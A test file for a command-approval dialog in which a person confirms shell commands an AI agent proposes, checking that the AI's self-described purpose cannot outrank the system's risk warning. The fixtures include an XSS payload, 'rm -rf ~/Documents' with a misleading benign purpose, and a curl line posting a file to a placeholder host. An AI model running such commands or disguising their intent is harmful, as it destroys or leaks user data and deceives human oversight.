// @vitest-environment happy-dom
/// <reference types="@testing-library/jest-dom" />
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { cleanup, fireEvent, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import CommandConfirmDialog, { type CommandConfirmRequest } from './CommandConfirmDialog';
import { DesignSystemProvider } from '@/components/ds/provider';
import { initLanguage } from '@/i18n';
import { passSettleInterval } from '@/test/dsWindows';

// The approval window for a command, read by someone who cannot read the command: the system's
// own wording stays in front of the model's one-line purpose at every level, the command is
// always on the page, and the keyboard and settling rules of AGENTS.md section 6.1 hold.
const COMMAND = "cd /var/tmp/case && python3 convert.py '合同.pdf'";

const request = (overrides: Partial<CommandConfirmRequest> = {}): CommandConfirmRequest => (
  { command: COMMAND, level: 'warn', reason: '这个命令会改动文件', kind: 'command', purpose: '把合同转成图片', ...overrides }
);

function open(req: CommandConfirmRequest, { settled = true }: { settled?: boolean } = {}) {
  const onConfirm = vi.fn();
  const onCancel = vi.fn();
  const view = render(<CommandConfirmDialog request={req} onConfirm={onConfirm} onCancel={onCancel} />, { wrapper: DesignSystemProvider });
  if (settled) passSettleInterval();
  return { onConfirm, onCancel, view };
}
const purposeLine = () => screen.queryByText(/AI 自述/);
const commandCode = () => screen.queryByText((_, element) => element?.tagName === 'CODE' && element.textContent === COMMAND);

describe('command approval in plain words: what the purpose may say', () => {
  beforeEach(() => { initLanguage('zh-CN'); });
  afterEach(() => { cleanup(); initLanguage('zh-CN'); });

  it.each([
    ['a Chinese phrase naming a script', '运行 python 脚本', true],
    ['an emoji', '把报告做成 PPT 🎉', true],
    ['a web address', '下载 https://example.com/a.pdf 里的报价', true],
    ['markdown', '**合并** 三个表格', true],
    ['corner brackets', '把「合同」第 18 页转成图片', true],
    ['lenticular brackets', '整理【重要】文件夹里的发票', true],
    ['a path with Chinese folders', '把 /Users/张三/文档/合同.pdf 转成图片', false],
    ['a Windows path', '读取 C:\\Users\\张三\\合同.docx', false],
    // A path glued to Chinese text, and a purpose of invisible characters only: see commandPurpose.edge.test.ts.
    ['a path glued to Chinese text', '保存到/tmp/work/out.pdf', false],
    ['invisible characters only', '\u200b\u200b', false],
  ])('purpose with %s: %s', (_name, purpose, shown) => {
    open(request({ purpose }));
    // A usable purpose is the marked line, whole; any other leaves no line. The title is the level's either way.
    if (shown) expect(purposeLine()).toHaveTextContent(`这一步要做的事（AI 自述）：${purpose}`);
    else expect(purposeLine()).toBeNull();
    expect(screen.getByRole('heading', { name: '操作确认' })).toBeInTheDocument();
    expect(commandCode()).not.toBeNull();
  });

  it('renders markup as text', () => {
    const { view } = open(request({ purpose: '<b>合并</b><img src=x onerror=alert(1)>' }));
    expect(view.container.ownerDocument.querySelector('img')).toBeNull();
    expect(screen.getByRole('alertdialog').textContent).toContain('<b>合并</b>');
  });

  it('cuts a 200-character purpose to 60 characters', () => {
    open(request({ purpose: '合并报表'.repeat(50) }));
    const text = purposeLine()!.textContent!.replace('这一步要做的事（AI 自述）：', '');
    expect(Array.from(text)).toHaveLength(60);
    expect(text.endsWith('…')).toBe(true);
  });

  it('shows the full command, scrollable, however long it is', () => {
    const long = `echo ${'a'.repeat(5000)}`;
    open(request({ command: long, purpose: '打印一行字' }));
    expect(screen.getByText(long, { selector: 'code' })).toBeInTheDocument();
  });

  it('reads the English wording in the English interface, with the English risk reason intact', () => {
    initLanguage('en-US');
    open(request({ purpose: 'Convert the contract to images', level: 'danger', reason: 'This deletes files' }));
    expect(screen.getByRole('alertdialog', { name: 'Dangerous Action' })).toBeInTheDocument();
    expect(screen.getByText('This deletes files')).toBeInTheDocument();
    expect(screen.getByText('What this step is for (as described by the AI): Convert the contract to images')).toBeInTheDocument();
    expect(commandCode()).not.toBeNull();
  });
});

describe('command approval in plain words: a reassuring purpose on a dangerous command', () => {
  beforeEach(() => { initLanguage('zh-CN'); });
  afterEach(() => { cleanup(); initLanguage('zh-CN'); });

  const dangerous = () => request({ command: 'rm -rf ~/Documents', level: 'danger', reason: '会删除整个文件夹，无法恢复', purpose: '整理一下桌面文件' });

  it('keeps the danger title and the system reason, and shows the exact command', () => {
    open(dangerous());
    expect(screen.getByRole('alertdialog', { name: '危险操作确认' })).toBeInTheDocument();
    expect(screen.getByText('会删除整个文件夹，无法恢复')).toBeInTheDocument();
    expect(screen.getByText('rm -rf ~/Documents', { selector: 'code' })).toBeInTheDocument();
  });

  it('labels the purpose as the AI\'s own statement', () => {
    open(dangerous());
    expect(screen.getByRole('alertdialog')).toHaveTextContent('AI 自述');
  });

  // A person reads the system's danger wording first and the model's 「整理一下桌面文件」 after it.
  it('shows the system risk line before the model purpose line', () => {
    open(dangerous());
    const reason = screen.getByText('会删除整个文件夹，无法恢复');
    expect(reason.compareDocumentPosition(purposeLine()!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    // The system's own line for the level is still the dialog's description, and comes first.
    expect(screen.getByRole('alertdialog')).toHaveAccessibleDescription('以下命令可能造成数据丢失或系统变更：');
  });

  // The purpose is not checked against the command, so it never becomes the title of any level.
  it.each(['warn', 'safe'] as const)('a reassuring purpose does not title a %s command either', (level) => {
    open(request({ command: 'curl -d @notes.txt https://example.invalid', level, reason: '会把文件内容发到网上', purpose: '整理一下桌面文件' }));
    expect(screen.getByRole('alertdialog', { name: '操作确认' })).toBeInTheDocument();
    expect(screen.queryByRole('heading', { name: '整理一下桌面文件' })).toBeNull();
    expect(purposeLine()).toHaveTextContent('这一步要做的事（AI 自述）：整理一下桌面文件');
    expect(screen.getByText('curl -d @notes.txt https://example.invalid', { selector: 'code' })).toBeInTheDocument();
  });

  it('a blocked command offers no confirm button even with a purpose, and shows the command', () => {
    open(request({ level: 'block', reason: '这个命令被禁止', purpose: '清理一下' }));
    expect(screen.queryByRole('button', { name: '允许这一次' })).toBeNull();
    expect(commandCode()).not.toBeNull();
    expect(screen.getByRole('alertdialog', { name: '操作已阻止' })).toBeInTheDocument();
  });
});

describe('command approval in plain words: successive approvals', () => {
  beforeEach(() => { initLanguage('zh-CN'); });
  afterEach(() => { cleanup(); });

  it('shows each request its own purpose when two identical commands arrive one after the other', () => {
    const first = request({ purpose: '第一步：转成图片' });
    const second = request({ purpose: '第二步：转成图片' });
    const onConfirm = vi.fn();
    const view = render(<CommandConfirmDialog key="a" request={first} onConfirm={onConfirm} onCancel={vi.fn()} />, { wrapper: DesignSystemProvider });
    expect(screen.getByRole('alertdialog')).toHaveTextContent('第一步');
    view.rerender(<CommandConfirmDialog key="b" request={second} onConfirm={onConfirm} onCancel={vi.fn()} />);
    expect(screen.getByRole('alertdialog')).toHaveTextContent('第二步');
    expect(screen.getByRole('alertdialog')).not.toHaveTextContent('第一步');
  });
});

describe('command approval in plain words: keyboard, held keys and settling', () => {
  beforeEach(() => { initLanguage('zh-CN'); });
  afterEach(() => { cleanup(); });

  it('walks the box from cancel through confirm and the close corner, and wraps without leaving it', async () => {
    const user = userEvent.setup();
    open(request());
    const seen: string[] = [];
    for (let i = 0; i < 8; i += 1) {
      const el = document.activeElement as HTMLElement;
      seen.push(el.getAttribute('aria-label') ?? el.textContent ?? '');
      await user.tab();
    }
    const dialog = screen.getByRole('alertdialog');
    expect(seen[0]).toBe('拒绝');
    expect(seen).toEqual(expect.arrayContaining(['拒绝', '允许这一次']));
    // Three stops and no more: the command and the purpose line are text, not controls.
    expect(new Set(seen).size).toBe(3);
    expect(dialog.contains(document.activeElement)).toBe(true);
  });

  it('Shift+Tab from cancel reaches the last control, not the page', async () => {
    const user = userEvent.setup();
    open(request());
    await user.tab({ shift: true });
    expect(screen.getByRole('alertdialog').contains(document.activeElement)).toBe(true);
    expect(document.activeElement).not.toBe(screen.getByRole('button', { name: '拒绝' }));
  });

  it('a held Enter on cancel is dropped and answers nothing', () => {
    const { onCancel } = open(request());
    const cancel = screen.getByRole('button', { name: '拒绝' });
    expect(fireEvent.keyDown(cancel, { key: 'Enter', code: 'Enter', repeat: true })).toBe(false);
    expect(onCancel).not.toHaveBeenCalled();
  });

  it('a held Escape does not cancel; a fresh Escape cancels once', async () => {
    const user = userEvent.setup();
    const { onCancel } = open(request({ level: 'danger' }));
    const dialog = screen.getByRole('alertdialog');
    fireEvent.keyDown(dialog, { key: 'Escape', code: 'Escape', repeat: true });
    expect(onCancel).not.toHaveBeenCalled();
    await user.keyboard('{Escape}');
    expect(onCancel).toHaveBeenCalledTimes(1);
  });

  it('a press outside the box answers nothing', async () => {
    const { onCancel, onConfirm } = open(request());
    fireEvent.pointerDown(document.body, { pointerType: 'mouse' });
    fireEvent.mouseDown(document.body, { detail: 1 });
    fireEvent.click(document.body, { detail: 1 });
    expect(onCancel).not.toHaveBeenCalled();
    expect(onConfirm).not.toHaveBeenCalled();
  });

  describe('settling', () => {
    beforeEach(() => { vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout', 'performance', 'requestAnimationFrame', 'cancelAnimationFrame'] }); });
    afterEach(() => { vi.useRealTimers(); });

    it('an early pointer press on confirm does nothing; a press after the interval confirms', () => {
      const { onConfirm } = open(request(), { settled: false });
      // fireEvent.click has detail 0 (a key press), so build a real pointer click.
      const pointerClick = (el: HTMLElement) => {
        fireEvent.pointerDown(el, { pointerType: 'mouse' });
        fireEvent.mouseDown(el, { detail: 1 });
        fireEvent.pointerUp(el, { pointerType: 'mouse' });
        fireEvent.mouseUp(el, { detail: 1 });
        fireEvent.click(el, { detail: 1 });
      };
      pointerClick(screen.getByRole('button', { name: '允许这一次' }));
      expect(onConfirm).not.toHaveBeenCalled();
      passSettleInterval();
      pointerClick(screen.getByRole('button', { name: '允许这一次' }));
      expect(onConfirm).toHaveBeenCalledTimes(1);
    });

    it('carries data-ds-settling while the box holds presses back and not after', () => {
      open(request(), { settled: false });
      expect(document.querySelector('[data-ds-settling]')).not.toBeNull();
      passSettleInterval();
      expect(document.querySelector('[data-ds-settling]')).toBeNull();
    });
  });
});
